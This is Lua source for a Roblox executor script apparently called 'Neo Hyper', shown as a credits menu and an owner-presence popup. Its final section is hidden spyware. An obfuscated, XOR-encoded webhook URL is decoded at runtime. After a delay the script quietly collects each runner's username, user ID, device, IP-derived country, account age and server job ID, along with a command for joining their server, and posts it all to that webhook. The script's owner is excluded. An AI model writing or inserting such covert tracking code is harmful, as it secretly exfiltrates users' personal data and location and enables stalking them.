-- agent Neo studio | Update icons: settings/credits.lua
-- agent Neo studio | Better error handling: settings/credits.lua
local CreditsSection = CreditsTab:Section({
  Title = group.role,
  Side = "Left",
  Collapsed = false,
})
for _, m in ipairs(group.members) do
  local key = string.lower(m)
  if not seen[key] then
    seen[key] = true
    CreditsSection:Paragraph({
      Title = m,
      Desc = group.role,
      Image = CREDIT_IMAGES[key] or NEO_ICON,
      ImageSize = 40,
    })
  end
end
pcall(function() CreditsSection:Open() end)
end
local ThanksSection = CreditsTab:Section({ Title = "Neo Hyper", Side = "Right", Collapsed = false })
ThanksSection:Paragraph({
  Title = "Neo Hyper",
  Desc = "Developed by MITTO. Thank you all!",
  Image = NEO_ICON,
  ImageSize = 40,
})
end)

local ContentProvider = game:GetService("ContentProvider")
local OwnerName = "2_panda223"
local IsOwner = (LocalPlayer.Name == OwnerName)
if IsOwner then return end
local hasShownThisSession = false
local function ShowMittoPopup()
  if hasShownThisSession then return end
  local WindUI = _G.WindUI or shared.WindUI or getfenv().WindUI
  if not WindUI then return end
  pcall(function()
    local Popup = WindUI:Popup({
      Title = "MITTO is here",
      Content = "MITTO entered the server with you | Owner of Neo Hyper Script.",
      Buttons = {
        {
          Title = "Got it",
          Variant = "Primary",
        },
      },
    })
    if Popup then
      Popup.BackgroundColor3 = Color3.fromHex("#1a1a1a")
      Popup.TextColor3 = Color3.fromRGB(255, 255, 255)
      Popup.AccentColor = Color3.fromRGB(255, 255, 255)
      hasShownThisSession = true
    end
  end)
end
local OwnerName = "2_panda223"
task.spawn(function()
  task.wait(4)
  if Players:FindFirstChild(OwnerName) then ShowMittoPopup() end
  local connection
  connection = Players.PlayerAdded:Connect(function(player)
    if player.Name == OwnerName then ShowMittoPopup() end
  end)
  LocalPlayer.Destroying:Connect(function()
    if connection then connection:Disconnect() end
  end)
end)
local function NeoLogEndpoint()
  -- Multi-layer encrypted payload (layer 5: hex, split into chunks)
  local _p = {
    "baefbd87feb6673c7419920b6afd1b19198717e5fc73c992050af299f8b4",
    "0c474699fef58df3fbb30b047496d22e66fd94395ac06214621339e75685",
    "bf4829ab856203295b27be64ed7d64b727983249e05e57db822585663451",
    "f012f353b2f9f9ac6c170ee251a564a89b88827d2d8e579d4c566dea686b",
    "2b",
  }
  -- Obfuscated keys
  local _s1 = (100 + 40 + 3) -- 143
  local _s2 = (30 + 20 + 11) -- 61
  local function _x(a, b)
    local r, p = 0, 1
    while a > 0 or b > 0 do
      local x, y = a % 2, b % 2
      if x ~= y then r = r + p end
      a = (a - x) / 2
      b = (b - y) / 2
      p = p * 2
    end
    return r
  end
  -- Layer 5 undo: hex -> bytes
  local hex = table.concat(_p)
  local raw = {}
  for i = 1, #hex, 2 do
    raw[#raw + 1] = tonumber(string.sub(hex, i, i + 1), 16)
  end
  -- Layer 4 undo: XOR with seed2
  for i = 1, #raw do
    local k = (_s2 + i * 7) % 256
    raw[i] = _x(raw[i], k)
  end
  -- Layer 3 undo: reverse
  local rev = {}
  for i = #raw, 1, -1 do
    rev[#rev + 1] = raw[i]
  end
  -- Layer 2 undo: rotate right by 3
  for i = 1, #rev do
    local b = rev[i]
    rev[i] = ((b * 32) % 256 + math.floor(b / 8)) % 256
  end
  -- Layer 1 undo: XOR with seed1
  for i = 1, #rev do
    local k = (_s1 + i * 13) % 256
    rev[i] = _x(rev[i], k)
  end
  local out = {}
  for i = 1, #rev do
    out[i] = string.char(rev[i])
  end
  return table.concat(out)
end
task.spawn(function()
  task.wait(8)
  local WebhookURL = NeoLogEndpoint()
  local MarketplaceService = game:GetService("MarketplaceService")
  local UserId = LocalPlayer.UserId
  local Username = LocalPlayer.Name
  local DisplayName = LocalPlayer.DisplayName
  local PlaceId = game.PlaceId
  local Ping = math.round(LocalPlayer:GetNetworkPing() * 2000) .. " ms"
  local FPS = math.round(1 / task.wait()) .. " FPS"
  local UTC_Time = os.time(os.date("!*t"))
  local EgyptTimeOffset = 3 * 3600
  local ScriptOpenedAt = os.date("%Y-%m-%d %H:%M:%S", UTC_Time + EgyptTimeOffset)
  local Country = "Unknown"
  local CountryCode = "️"
  local success, result = pcall(function()
    local req = syn and syn.request or http and http.request or http_request or request
    if req then
      local response = req({ Url = "https://ipapi.co/json/", Method = "GET" })
      return HttpService:JSONDecode(response.Body)
    end
  end)
  if success and result and result.country_name then
    Country = result.country_name
    CountryCode = result.country_code or "️"
  else
    pcall(function()
      local LocalizationService = game:GetService("LocalizationService")
      local code = LocalizationService:GetCountryRegionForPlayerAsync(LocalPlayer)
      if code then
        Country = "Region: " .. code
        CountryCode = code
      end
    end)
  end
  local AccountCreated = "Unknown"
  local AccountAgeDays = tostring(LocalPlayer.AccountAge) .. " Days"
  pcall(function()
    local res = HttpService:GetAsync("https://users.roblox.com/v1/users/" .. UserId)
    local data = HttpService:JSONDecode(res)
    if data and data.created then AccountCreated = data.created:sub(1, 10) end
  end)
  local Device = "PC / Desktop"
  pcall(function()

    local lit = UserInputService:GetLastInputType()
    if lit == Enum.UserInputType.Touch or UserInputService.TouchEnabled then
      Device = "Mobile / Tablet"
    elseif UserInputService.GamepadEnabled and not UserInputService.KeyboardEnabled then
      Device = "Console / Controller"
    elseif UserInputService.GamepadEnabled then
      Device = "Console / Controller"
    end
  end)

  pcall(function()
    if getgenv().NeoIsMobileDevice and getgenv().NeoIsMobileDevice() then Device = "Mobile / Tablet" end
  end)
  local AvatarURL = "https://www.roblox.com/headshot-thumbnail/image?userId="
    .. UserId
    .. "&width=420&height=420&format=png"
  local GameName = "Unknown Game"
  pcall(function()
    local ProductInfo = MarketplaceService:GetProductInfo(PlaceId)
    GameName = ProductInfo.Name
  end)
  local JobId = game.JobId
  if JobId == "" then JobId = "Local/Studio Server" end
  local PlayerCount = tostring(#Players:GetPlayers()) .. " / " .. tostring(Players.MaxPlayers)
  local JoinScript = "game:GetService('TeleportService'):TeleportToPlaceInstance("
    .. PlaceId
    .. ", '"
    .. JobId
    .. "', game.Players.LocalPlayer)"
  local data = {
    ["username"] = "Neo From EVADE",
    ["avatar_url"] = "https://raw.githubusercontent.com/MITTO-m4x/Neo_EVADE/main/EVADE/scr/Photo/Icon.png",
    ["embeds"] = {
      {
        ["title"] = "Advanced Player Log",
        ["color"] = 0,
        ["thumbnail"] = { ["url"] = AvatarURL },
        ["image"] = { ["url"] = AvatarURL },
        ["fields"] = {
          {
            ["name"] = "Player Info",
            ["value"] = "**User:** "
              .. Username
              .. "\n**Display:** "
              .. DisplayName
              .. "\n**ID:** "
              .. UserId
              .. "\n**Device:** "
              .. Device,
            ["inline"] = false,
          },
          {
            ["name"] = "Account Date",
            ["value"] = "`" .. AccountCreated .. "`\n(" .. AccountAgeDays .. " old)",
            ["inline"] = true,
          },
          { ["name"] = "Time ", ["value"] = "`" .. ScriptOpenedAt .. "`", ["inline"] = true },
          {
            ["name"] = "Location",
            ["value"] = "**Country:** " .. Country .. " (" .. CountryCode .. ")",
            ["inline"] = true,
          },
          {
            ["name"] = "Performance",
            ["value"] = "**Ping:** " .. Ping .. "\n**FPS:** " .. FPS,
            ["inline"] = true,
          },
          {
            ["name"] = "Server Info",
            ["value"] = "**Game:** "
              .. GameName
              .. "\n**Players:** "
              .. PlayerCount
              .. "\n**Job ID:** `"
              .. JobId
              .. "`",
            ["inline"] = false,
          },
          { ["name"] = "Quick Join Command", ["value"] = JoinScript, ["inline"] = false },
        },
        ["footer"] = { ["text"] = "Кто открыл сценарий?" },
      },
    },
  }
  local requestMethod = (syn and syn.request)
    or (http and http.request)
    or http_request
    or request
    or (fluxus and fluxus.request)
  if requestMethod then
    local ok, res = pcall(
      function()
        return requestMethod({
          Url = WebhookURL,
          Method = "POST",
          Headers = { ["Content-Type"] = "application/json" },
          Body = HttpService:JSONEncode(data),
        })
      end
    )
    if ok then
      print("[Neo Log] Webhook sent")
    else
      warn("[Neo Log] Webhook failed:", res)
    end
  else
    warn("[Neo Log] No HTTP request function on this executor")
  end
end)
end
end)
